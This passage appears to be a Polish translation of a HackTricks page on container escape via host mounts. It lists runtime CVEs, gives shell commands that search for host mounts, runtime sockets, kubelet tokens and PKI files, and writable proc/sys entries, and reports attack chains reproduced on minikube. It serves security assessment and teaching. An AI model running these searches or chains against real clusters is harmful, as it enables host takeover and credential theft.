Pamięć masowa środowiska uruchomieniowego hosta może tworzyć podobną ścieżkę nawet bez jawnego montowania wiążącego. [CVE-2021-41091](https://github.com/moby/moby/security/advisories/GHSA-3fwx-pjgw-3558) umożliwiała nieuprzywilejowanemu użytkownikowi hosta przechodzenie przez podkatalogi danych Dockera i wykonywanie plików z systemu plików kontenera; Moby naprawił uprawnienia w wersji 20.10.9 i informuje, że działające kontenery trzeba ponownie uruchomić, aby skorygować ich katalogi. Sprawdź dokładne ścieżki zamontowane pod `overlay2/<id>/merged` oraz uprawnienia do przeszukiwania katalogu każdego z rodziców, a następnie ustal, czy UID 0 w kontenerze mapuje się na UID 0 hosta, czy dostępny jest rzeczywisty plik wykonywalny należący do roota i mający ustawiony bit SetUID oraz czy widok hosta pozwala na wykonanie z SetUID. Kontenery działające bez uprawnień roota lub z mapowaniem przestrzeni nazw użytkowników, `nosuid`, `noexec`, `no_new_privs` oraz polityka MAC mogą zmienić wynik. Sama wersja środowiska uruchomieniowego lub dostępna do przejścia ścieżka to jedynie wskazówka do dalszej analizy, a nie dowód na uzyskanie uprawnień roota hosta; sprawdź metadane punktów montowania i plików, nie uruchamiając potencjalnie podatnego pliku wykonywalnego.

## <span class="translation-source-anchor" id="mount-related-cves"></span>Luki CVE związane z montowaniem

Montowanie zasobów hosta wiąże się również z podatnościami środowisk uruchomieniowych. Do ważnych przykładów z ostatniego czasu należą:

- `CVE-2024-21626` w `runc`, gdzie wyciekły deskryptor pliku katalogu mógł sprawić, że katalog roboczy znajdował się w systemie plików hosta.
- `CVE-2024-23651`, `CVE-2024-23652` i `CVE-2024-23653` w BuildKit, gdzie złośliwe pliki Dockerfile, frontendy i przepływy `RUN --mount` mogły ponownie umożliwić dostęp do plików hosta, ich usuwanie lub uzyskanie podwyższonych uprawnień podczas kompilacji.
- `CVE-2024-1753` w przepływach kompilacji Buildah i Podman, gdzie spreparowane montowania bind podczas kompilacji mogły udostępnić `/` z prawem do odczytu i zapisu.
- `CVE-2025-47290` w `containerd` 2.1.0, gdzie atak typu TOCTOU podczas rozpakowywania obrazu mógł pozwolić specjalnie spreparowanemu obrazowi na modyfikację systemu plików hosta podczas pobierania.

Te luki CVE mają tu znaczenie, ponieważ pokazują, że obsługa montowań zależy nie tylko od konfiguracji operatora. Samo środowisko uruchomieniowe może również powodować warunki umożliwiające ucieczkę przez montowanie.

## <span class="translation-source-anchor" id="checks"></span>Kontrole

Użyj tych poleceń, aby szybko znaleźć najbardziej krytyczne ekspozycje wynikające z montowania:

```bash
mount
find / -maxdepth 3 \( -path '/host*' -o -path '/mnt*' -o -path '/rootfs*' \) -type d 2>/dev/null | head -n 100
find / -maxdepth 4 -type s \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
find /host-var/lib/kubelet -maxdepth 3 \( -type f -o -type s \) 2>/dev/null | egrep 'pki|token|device-plugins|pod-resources|plugins(_registry)?' | head -n 100
ls -ld /host/opt/cni/bin /host/etc/cni/net.d 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

Na co warto zwrócić uwagę:

- Główny katalog hosta, `/proc`, `/sys`, `/var` i gniazda środowiska uruchomieniowego to ustalenia o najwyższym priorytecie.
- Zapisywalne wpisy w proc/sys często oznaczają, że montowanie udostępnia globalne dla hosta mechanizmy sterujące jądrem, a nie bezpieczny widok kontenera.
- Zamontowane ścieżki `/var` wymagają analizy poświadczeń i sąsiednich obciążeń, a nie tylko systemu plików.
- Katalogi stanu kubeleta oraz ścieżki CNI/wtyczek wymagają takiego samego priorytetu jak gniazda środowiska uruchomieniowego, ponieważ często znajdują się bezpośrednio na ścieżce tworzenia podów i dystrybucji poświadczeń w węźle.

## <span class="translation-source-anchor" id="local-validation-status"></span>Stan lokalnej walidacji

Praktyczne łańcuchy ataku opisane na tej stronie sprawdzono na lokalnym węźle minikube z systemem Linux. Walidacja odtworzyła:

- odczyt i zapis za pośrednictwem tymczasowego zapisywalnego hostPath
- wykrywanie tokenów ServiceAccount i zamontowanych sekretów za pośrednictwem `/var/lib/kubelet/pods`
- pomyślne uwierzytelnienie w API Kubernetes za pomocą aktywnego tokenu odzyskanego z zamontowanego stanu kubeleta
- wykrywanie z prawem tylko do odczytu sąsiedniego systemu plików Docker `overlay2` za pośrednictwem zamontowanego `/var`
- utworzenie przez Docker API kontenera równorzędnego z montowaniem bind hosta tylko do odczytu za pośrednictwem zamontowanego `docker.sock`
- opóźnione wykonanie w hoście za pośrednictwem tymczasowego mechanizmu wywoływanego przez hosta
- symulacja opakowania CNI, która zachowywała oryginalne argumenty wtyczki, standardowe wejście i sposób wykonania

Ten sam węzeł udostępniał `core_pattern`, `modprobe`, `binfmt_misc/register`, `kallsyms`, `kcore` i `config.gz`, ale nie udostępniał `uevent_helper`, zmiennych EFI, wpisów termicznych ani `sched_debug`. Nie uruchamiano destrukcyjnych wyzwalaczy jądra. Potwierdza to, że łańcuchy obejmujące uprawnienia roota na hoście, `/var`, stan kubeleta, gniazda i mechanizmy wywoływane przez hosta można odtworzyć, natomiast techniki wykorzystujące pomocnicze mechanizmy procfs/sysfs muszą zależeć od konkretnego jądra, trybu montowania, ścieżki ładunku i wyzwalacza.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Lokalne pliki i ścieżki używane przez kubeleta](https://kubernetes.io/docs/reference/node/kubelet-files/)
- [2] [Kontener cilium-agent może uzyskać dostęp do hosta przez montowanie `hostPath`](https://github.com/cilium/cilium/security/advisories/GHSA-4hc4-pgfx-3mrx)

{{#include ../../../banners/hacktricks-training.md}}
